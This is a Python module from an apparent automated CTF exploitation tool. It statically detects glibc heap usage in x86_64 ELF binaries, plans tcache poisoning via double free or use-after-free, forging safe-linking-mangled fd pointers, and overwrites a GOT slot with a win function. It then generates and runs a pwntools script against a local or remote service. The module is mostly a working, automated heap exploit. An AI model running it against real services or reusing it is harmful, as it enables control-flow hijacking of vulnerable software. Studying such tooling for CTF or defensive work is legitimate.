"""glibc heap strategy family (tcache basics).

Scope is deliberately narrow and honest:

- static detection of heap usage (malloc/free/calloc/realloc imports, a
  read-into-heap primitive) and of the bundled glibc version when a companion
  libc is present (tcache exists since glibc 2.26, fd mangling aka
  safe-linking since glibc 2.32);
- a pure payload core for tcache poisoning via double free / UAF: overwrite
  the fd of the freed tcache head so the next allocations land on a chosen
  address, whose data is then written there (win function into a GOT slot).
  Validated in tests against a small tcache model, not a real glibc heap;
- a menu-driven pwntools script (same interaction model as menu_ret2libc)
  that replays the plan steps and then triggers the hijacked call. The menu
  protocol is best-effort (defaults alloc=1 free=2 edit=3 print=4); the
  script probes it first and reports H-MENU-FAIL honestly when the service
  does not answer the expected way. A leak probe recovers the heap page bits
  so mangled (safe-linking) fd variants can be forged when the print
  primitive leaks a pointer.

Out of scope this phase: fastbin dup, unlink, largebin attacks, libc leak
chains (system / __free_hook) and PIE-base recovery without a leak. Heap
binaries with a reachable stack win path stay with the stack strategies,
which score higher. Data writes assume a raw read()/fgets() style primitive;
a scanf("%s") write path cannot carry NUL bytes (a p64 payload with zero
bytes gets truncated), so the plan records the write primitive it saw.
"""

from __future__ import annotations

import logging
import os
import platform
import re
import struct
import time
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.analysis import has_win_name
from triage_web.autopwn.runner import extract_flags, run_script, stage_dummy_flag, target_kind
from triage_web.loader import BinaryLoader, reloc_symtab

log = logging.getLogger("triage-web")

DEFAULT_PATTERN = r"flag\{[^}\n]{4,190}\}"

# --------------------------------------------------------------------------
# static detection
# --------------------------------------------------------------------------

HEAP_FUNCS = frozenset({"malloc", "free", "calloc", "realloc"})
_SCANF_FAMILY = {"scanf", "__isoc99_scanf", "fscanf", "sscanf"}
_RAW_SINKS = {"read", "fgets", "gets", "fread"}
TCACHE_VERSION = (2, 26)
SAFE_LINKING_VERSION = (2, 32)

_SCAN_CAP = 2 * 1024 * 1024
_LIBC_READ_CAP = 2 * 1024 * 1024

# The version banner sits in libc .rodata, e.g.: GNU C Library (Ubuntu GLIBC
# 2.35-0ubuntu3.6) stable release version 2.35. The non-greedy match lands on
# the "version N.N" after "stable release", skipping the parenthesised package
# version.
_GLIBC_VERSION_RE = re.compile(rb"GNU C Library.*?version (\d+)\.(\d+)", re.S)


def glibc_version_from_bytes(data: bytes) -> tuple[int, int] | None:
    """(major, minor) from a glibc version banner, None when absent."""
    m = _GLIBC_VERSION_RE.search(data[:_LIBC_READ_CAP])
    if m is None:
        return None
    return int(m.group(1)), int(m.group(2))


@dataclass(frozen=True)
class HeapProbe:
    is_amd64_elf: bool
    heap_funcs: frozenset[str]
    string_sink: bool  # scanf-family import and a "%s" format in the image
    raw_sink: bool  # read()/fgets()/gets()/fread imported beside heap funcs
    glibc_version: tuple[int, int] | None
    tcache: bool | None  # None = version unknown
    safe_linking: bool | None  # None = version unknown

    @property
    def write_primitive(self) -> bool:
        return self.string_sink or self.raw_sink


def heap_probe(path: str, companions: dict[str, str] | None = None) -> HeapProbe | None:
    """Static heap-usage probe: heap imports, write-into-heap signals and the
    bundled glibc version (tcache / safe-linking capability)."""
    try:
        ldr = BinaryLoader(path)
    except Exception:
        return None
    try:
        imports = {i["name"].split("@")[0] for i in ldr.get_imports()}
        try:
            raw = bytes(ldr._raw[:_SCAN_CAP])
        except Exception:  # pragma: no cover - loader always has _raw
            raw = b""
        version = None
        libc = (companions or {}).get("libc")
        if libc:
            try:
                version = glibc_version_from_bytes(Path(libc).read_bytes()[:_LIBC_READ_CAP])
            except OSError:
                version = None
        return HeapProbe(
            is_amd64_elf=ldr.fmt == "ELF" and ldr.arch == "x86_64",
            heap_funcs=frozenset(imports & HEAP_FUNCS),
            string_sink=bool(imports & _SCANF_FAMILY) and b"%s" in raw,
            raw_sink=bool(imports & _RAW_SINKS),
            glibc_version=version,
            tcache=None if version is None else version >= TCACHE_VERSION,
            safe_linking=None if version is None else version >= SAFE_LINKING_VERSION,
        )
    except Exception:
        return None
    finally:
        try:
            ldr.close()
        except Exception:  # pragma: no cover - close is best-effort
            log.debug("ldr.close failed during heap probe", exc_info=True)


# --------------------------------------------------------------------------
# payload core (pure; unit-tested against a tcache model)
# --------------------------------------------------------------------------

# 8-byte placeholders the replay script swaps per fd variant / target value.
# Printable on purpose: they must survive debugging and must not look like
# address bytes.
PH_FD = b"FD-fd-FD-"
PH_VALUE = b"VU-va-LU-"


@dataclass(frozen=True)
class HeapStep:
    op: str  # "alloc" | "free" | "edit" | "print"
    idx: int
    size: int = 0
    data: bytes = b""


@dataclass(frozen=True)
class PoisonPlan:
    steps: tuple[HeapStep, ...]
    fd_variants: tuple[int, ...]
    target: int
    value: int
    note: str


def forge_tcache_fd(target: int, chunk_addr: int | None, safe_linking: bool | None) -> int | None:
    """fd to write into a freed tcache chunk so malloc returns `target`.

    glibc 2.32+ mangles the stored fd: stored = (chunk_addr >> 12) ^ fd. When
    the mangle is required but the freed chunk's address is unknown this
    returns None instead of guessing."""
    if safe_linking and chunk_addr is None:
        return None
    if safe_linking:
        return (chunk_addr >> 12) ^ target
    return target


def poison_fd_candidates(
    target: int, chunk_addr: int | None = None, safe_linking: bool | None = None
) -> tuple[int, ...]:
    """fd encodings to try in order; unknown glibc -> both, raw first."""
    if safe_linking is True:
        mangled = forge_tcache_fd(target, chunk_addr, True)
        return (mangled,) if mangled is not None else ()
    if safe_linking is False:
        return (target,)
    mangled = forge_tcache_fd(target, chunk_addr, True) if chunk_addr is not None else None
    return (target, mangled) if mangled is not None else (target,)


def tcache_poison_plan(
    target: int,
    value: int,
    *,
    safe_linking: bool | None = None,
    chunk_addr: int | None = None,
    alloc_size: int = 0x88,
    trigger: HeapStep | None = None,
    note: str = "",
) -> PoisonPlan | None:
    """Double-free / UAF tcache poison: alloc two chunks, free both, edit the
    freed head's fd (UAF), then take two allocations - the second lands on
    `target` and its data (p64(value)) is written there. `trigger` fires the
    hijacked call (free of a live note when the target is a free@got slot).
    Steps carry PH_FD/PH_VALUE placeholders the replay script substitutes per
    fd variant. Returns None when the required fd encoding cannot be derived."""
    variants = poison_fd_candidates(target, chunk_addr, safe_linking)
    if not variants:
        return None
    steps = [
        HeapStep("alloc", 0, alloc_size),
        HeapStep("alloc", 1, alloc_size),
        HeapStep("free", 0),
        HeapStep("free", 1),
        HeapStep("edit", 1, data=PH_FD),
        HeapStep("alloc", 2, alloc_size),
        HeapStep("alloc", 3, alloc_size, data=PH_VALUE),
    ]
    if trigger is not None:
        steps.append(trigger)
    return PoisonPlan(tuple(steps), variants, target, value, note)


# --------------------------------------------------------------------------
# target selection
# --------------------------------------------------------------------------

_VALUE_EXCLUDE = {
    "main",
    "entry",
    "_start",
    "start",
    "_init",
    "_fini",
    "frame_dummy",
    "register_tm_clones",
    "deregister_tm_clones",
    "__do_global_dtors_aux",
    "__libc_csu_init",
    "__libc_csu_fini",
}

# GOT slot to hijack, most-useful first: free is re-triggerable straight from
# the menu; puts/printf fire on the next banner draw; exit on quit.
_GOT_PREFS = ("free", "puts", "printf", "exit", "malloc", "calloc", "realloc", "strlen", "memset", "read")


def _et_type(path: str) -> int | None:
    """ELF e_type (2 = ET_EXEC, 3 = ET_DYN); None when unreadable."""
    try:
        with open(path, "rb") as fh:
            hdr = fh.read(18)
    except OSError:
        return None
    if len(hdr) < 18 or hdr[:4] != b"\x7fELF":
        return None
    return struct.unpack_from("<H", hdr, 16)[0]


def _got_slots(ldr) -> dict[str, int]:
    """import name -> .rela.plt GOT slot address (empty when static/unparsed).

    Self-contained on purpose: no import of pie_leak / strat_srop, so this
    module does not couple to files another lane is editing."""
    elf = getattr(ldr, "_elf", None)
    if elf is None:
        return {}
    try:
        from elftools.elf.relocation import RelocationSection
    except ImportError:  # pragma: no cover - loader already requires pyelftools
        return {}
    slots: dict[str, int] = {}
    try:
        for sec in elf.iter_sections():
            if not isinstance(sec, RelocationSection) or sec.name not in (".rela.plt", ".rel.plt"):
                continue
            symtab = reloc_symtab(elf, sec)
            if symtab is None:
                continue
            for rel in sec.iter_relocations():
                sym = symtab.get_symbol(rel["r_info_sym"])
                if sym.name:
                    slots.setdefault(sym.name, int(rel["r_offset"]))
    except Exception:
        return {}
    return slots


def _pick_value(ldr) -> tuple[int | None, str]:
    """Address written into the hijacked slot: a win-named function when one
    exists, else a guess among the defined non-crt functions (honest note).
    Returns (None, reason) when the image offers nothing usable."""
    win: list[tuple[int, str]] = []
    other: list[tuple[int, str]] = []
    for name, addr in ldr.get_functions():
        if addr == 0 or name in _VALUE_EXCLUDE or name.startswith(("sub_", "__", ".")):
            continue
        if has_win_name(name):
            win.append((addr, name))
        else:
            other.append((addr, name))
    if win:
        addr, name = sorted(win)[0]
        return addr, f"win-named function {name}() at {addr:#x}"
    if other:
        addr, name = sorted(other)[0]
        return addr, f"uncalled-function guess {name}() at {addr:#x} (name is not win-shaped)"
    return None, "no usable in-image function to write into the hijacked slot"


def _pick_target(slots: dict[str, int]) -> tuple[int | None, str]:
    """GOT slot to point at the value (see _GOT_PREFS for the order).
    Returns (None, reason) when there is nothing to hijack."""
    for name in _GOT_PREFS:
        if name in slots:
            return slots[name], f"{name}@got at {slots[name]:#x}"
    return None, "no GOT slot to hijack (statically linked or PLT relocations unreadable)"


# --------------------------------------------------------------------------
# solve: emit + run the menu-driven tcache poisoning script
# --------------------------------------------------------------------------

_MENU = {"alloc": b"1", "free": b"2", "edit": b"3", "print": b"4"}

_HEAP_SCRIPT = r"""
import re, sys, time
from pwn import *

context.log_level = "error"
context.arch = "amd64"
EXE = %(exe)r
HOST = %(host)r
PORT = %(port)d
SIZE = %(size)d
TARGET = %(target)d
VALUE = %(value)d
FDS = %(static_fds)r
STEPS = %(steps)r
MENU_ALLOC = %(menu_alloc)r
MENU_FREE = %(menu_free)r
MENU_EDIT = %(menu_edit)r
MENU_PRINT = %(menu_print)r
FLAG_RE = re.compile(%(flag_re)r, re.I)

# fd encodings: %(fd_note)s

def connect():
    if PORT:
        return remote(HOST, PORT, timeout=10)
    return process(EXE)

def alloc(io, idx, size, data):
    io.send(MENU_ALLOC + b"\n")
    io.send(str(size).encode() + b"\n")
    if data:
        time.sleep(0.1)
        io.send(data + b"\n")

def free(io, idx):
    io.send(MENU_FREE + b"\n")
    io.send(str(idx).encode() + b"\n")

def edit(io, idx, data):
    io.send(MENU_EDIT + b"\n")
    io.send(str(idx).encode() + b"\n")
    time.sleep(0.1)
    io.send(data + b"\n")

def print_note(io, idx):
    io.send(MENU_PRINT + b"\n")
    io.send(str(idx).encode() + b"\n")

def drain(io, t=0.4):
    try:
        return io.recvrepeat(t)
    except EOFError:
        return b""

def quit(io):
    try:
        io.close()
    except Exception:
        pass

seen = b""
def watch(chunk):
    global seen
    seen += chunk
    m = FLAG_RE.search(seen)
    if m:
        print("H-FLAG " + m.group(0).decode(errors="replace"))
        sys.exit(0)

def replay(io, fd):
    for op, idx, size, data in STEPS:
        data = data.replace(b"FD-fd-FD-", p64(fd)).replace(b"VU-va-LU-", p64(VALUE))
        if op == "alloc":
            alloc(io, idx, size, data)
        elif op == "free":
            free(io, idx)
        elif op == "edit":
            edit(io, idx, data)
        elif op == "print":
            print_note(io, idx)

# sanity probe: alloc + print must echo the note back, else the menu profile
# (%(menu_help)s) does not match this service and everything below is noise
io = connect()
watch(drain(io, 0.3))
alloc(io, 0, SIZE, b"AAAABBBB")
watch(drain(io))
print_note(io, 0)
watch(drain(io, 0.6))
quit(io)
if b"AAAA" not in seen:
    print("H-MENU-FAIL alloc+print echoed nothing recognizable (menu profile: %(menu_help)s)")
    sys.exit(2)

# leak probe: free a lone note and print it. glibc 2.32+ stores a mangled fd
# ((chunk >> 12) ^ next), so a printed pointer yields the heap page bits the
# mangled variant needs. Raw-fd builds print 0 on an empty bin or the next
# chunk raw. Only hex-formatted output (0x...) can be parsed; decimal prints
# are honest misses here.
leak = 0
io = connect()
watch(drain(io, 0.3))
alloc(io, 9, SIZE, b"")
free(io, 9)
print_note(io, 9)
out = drain(io, 0.6)
watch(out)
quit(io)
for tok in re.findall(rb"0x[0-9a-fA-F]{5,16}", out):
    v = int(tok, 16)
    if v > 0x10000:
        leak = v

variants = list(FDS)
if leak:
    variants.append((leak >> 12) ^ TARGET)
    variants.append(leak ^ TARGET)
ordered = []
for fd in variants:
    if fd not in ordered and 0 <= fd < (1 << 64):
        ordered.append(fd)
ordered = ordered[:7]

for n, fd in enumerate(ordered):
    seen = b""
    io = connect()
    watch(drain(io, 0.3))
    replay(io, fd)
    data = drain(io, 1.0)
    watch(data)
    quit(io)
    print("H-FD-VARIANT %%d fd=%%#x wrote %%#x to %%#x; no flag yet" %% (n, fd, VALUE, TARGET))
print("H-MISS tcache poisoning ran with %%d fd variant(s); no flag in output" %% len(ordered))
"""


def _emit(template: str, **kw) -> str:
    return template % kw


@dataclass
class HeapResult:
    ok: bool = False
    flag: str | None = None
    reason: str = ""
    target: str = ""
    fd_variants: int = 0
    log: list[str] = field(default_factory=list)
    script: str | None = None


def _fd_note(version: tuple[int, int] | None, safe_linking: bool | None) -> str:
    """Honest bracket text: what the planner assumes about the fd encoding."""
    if version is None:
        return (
            "bundled glibc version unknown; raw fd tried first, mangled fd derived in-script"
            " from the leak probe when the print primitive leaks one; planning assumes a"
            " modern tcache-capable allocator and the leak probe disambiguates"
        )
    if safe_linking and version > (2, 39):
        return (
            f"glibc {version[0]}.{version[1]}: safe-linking assumed"
            " (scheme unchanged since 2.32); the mangled variant is derived"
            " in-script from the leak probe"
        )
    if safe_linking:
        return (
            "glibc 2.32+ mangles tcache fd as (chunk >> 12) ^ fd; the plain fd cannot work,"
            " the mangled variant is derived in-script from the leak probe"
        )
    if safe_linking is None:
        # a parsed version that predates the safe-linking scheme or could not
        # be bracketed: fall through to the raw note with the version named
        return f"glibc {version[0]}.{version[1]}: tcache fd assumed raw; the leak probe disambiguates"
    return "glibc below 2.32: tcache fd is stored raw"


def solve_heap(
    path: str,
    flag_pattern: str | None = None,
    *,
    host: str = "127.0.0.1",
    port: int | None = None,
    timeout: float = 120.0,
    server_cmd: str | None = None,
    companions: dict[str, str] | None = None,
) -> HeapResult:
    t0 = time.monotonic()
    log_lines: list[str] = []
    if target_kind(path) != "elf":
        return HeapResult(reason="not an elf; heap strategy not applicable", log=log_lines)
    probe = heap_probe(path, companions)
    if probe is None or not probe.is_amd64_elf:
        return HeapResult(reason="heap strategy covers x86_64 elf only", log=log_lines)
    if not probe.heap_funcs:
        return HeapResult(reason="no heap functions imported", log=log_lines)
    if _et_type(path) == 3:  # ET_DYN: position independent
        return HeapResult(
            reason="pie image: tcache target addresses need a static base or a leak chain (out of scope this phase)",
            log=log_lines,
        )

    ldr = BinaryLoader(path)
    try:
        value, value_note = _pick_value(ldr)
        if value is None:
            return HeapResult(reason=value_note, log=log_lines)
        slots = _got_slots(ldr)
        target, target_note = _pick_target(slots)
        if target is None:
            return HeapResult(reason=target_note, log=log_lines)
        slot_name = next((n for n in _GOT_PREFS if slots.get(n) == target), "")
    finally:
        try:
            ldr.close()
        except Exception:  # pragma: no cover - close is best-effort
            log.debug("ldr.close failed during heap solve", exc_info=True)

    if slot_name == "free":
        trigger = HeapStep("free", 0)
    else:
        # the banner/print path calls puts/printf/... ; hijacking those fires
        # on the next menu draw
        trigger = HeapStep("print", 0)
    # plan shape only: the steps carry the FD placeholder and the runner
    # script substitutes each candidate encoding; a safe-linking build with
    # no static chunk address yields an empty static list and the mangled
    # fd is derived in-script from the leak probe
    plan = tcache_poison_plan(target, value, safe_linking=False, trigger=trigger)
    if plan is None:  # pragma: no cover - raw encoding always yields a plan
        return HeapResult(reason="fd encoding could not be derived", log=log_lines)

    target_desc = f"{slot_name or 'got'}@{target:#x} value={value:#x}"
    static_fds = list(poison_fd_candidates(target, None, probe.safe_linking))
    fd_note = _fd_note(probe.glibc_version, probe.safe_linking)
    log_lines.append(f"tcache poison plan: {len(plan.steps)} steps, {target_desc}, {value_note}")

    remote_mode = port is not None or server_cmd is not None
    local_ok = platform.system() == "Linux"
    exe = str(Path(path).resolve())
    if not remote_mode and local_ok:
        staged = stage_dummy_flag(path, force=True)
        if staged is not None:
            exe = str(Path(os.path.join(str(staged), os.path.basename(path))).resolve())

    names = [m.decode() for m in _MENU.values()]
    menu_help = f"alloc={names[0]} free={names[1]} edit={names[2]} print={names[3]}"
    script = _emit(
        _HEAP_SCRIPT,
        exe=exe,
        host=host,
        port=port or 0,
        size=0x88,
        target=target,
        value=value,
        steps=[(s.op, s.idx, s.size, s.data) for s in plan.steps],
        static_fds=static_fds,
        menu_alloc=_MENU["alloc"],
        menu_free=_MENU["free"],
        menu_edit=_MENU["edit"],
        menu_print=_MENU["print"],
        menu_help=menu_help,
        fd_note=fd_note,
        flag_re=flag_pattern or DEFAULT_PATTERN,
    )
    res = HeapResult(target=target_desc, fd_variants=len(static_fds), log=log_lines, script=script)
    if not remote_mode and not local_ok:
        res.reason = "heap script generated; no local execution environment"
        return res

    budget = max(30.0, timeout - (time.monotonic() - t0))
    if remote_mode and server_cmd is not None:
        proc = run_script(script, timeout=budget, net="full", server_cmd=server_cmd, server_port=port)
    else:
        proc = run_script(script, timeout=budget)
    text = ((proc.stdout or b"") + (proc.stderr or b"")).decode("latin-1", "replace")
    flags = extract_flags(text, flag_pattern)
    if flags:
        res.ok = True
        res.flag = flags[0]
        res.reason = f"tcache poisoning wrote {value:#x} into {slot_name}@got and the hijacked call printed the flag"
        return res
    if "H-MENU-FAIL" in text:
        res.reason = "menu protocol mismatch: the heap menu defaults did not match this service; script kept"
        return res
    if "H-MISS" in text:
        res.reason = (
            "tcache poisoning script ran; no flag in output (fd encoding or target guess likely wrong); script kept"
        )
        return res
    res.reason = "heap script produced no recognizable result"
    return res
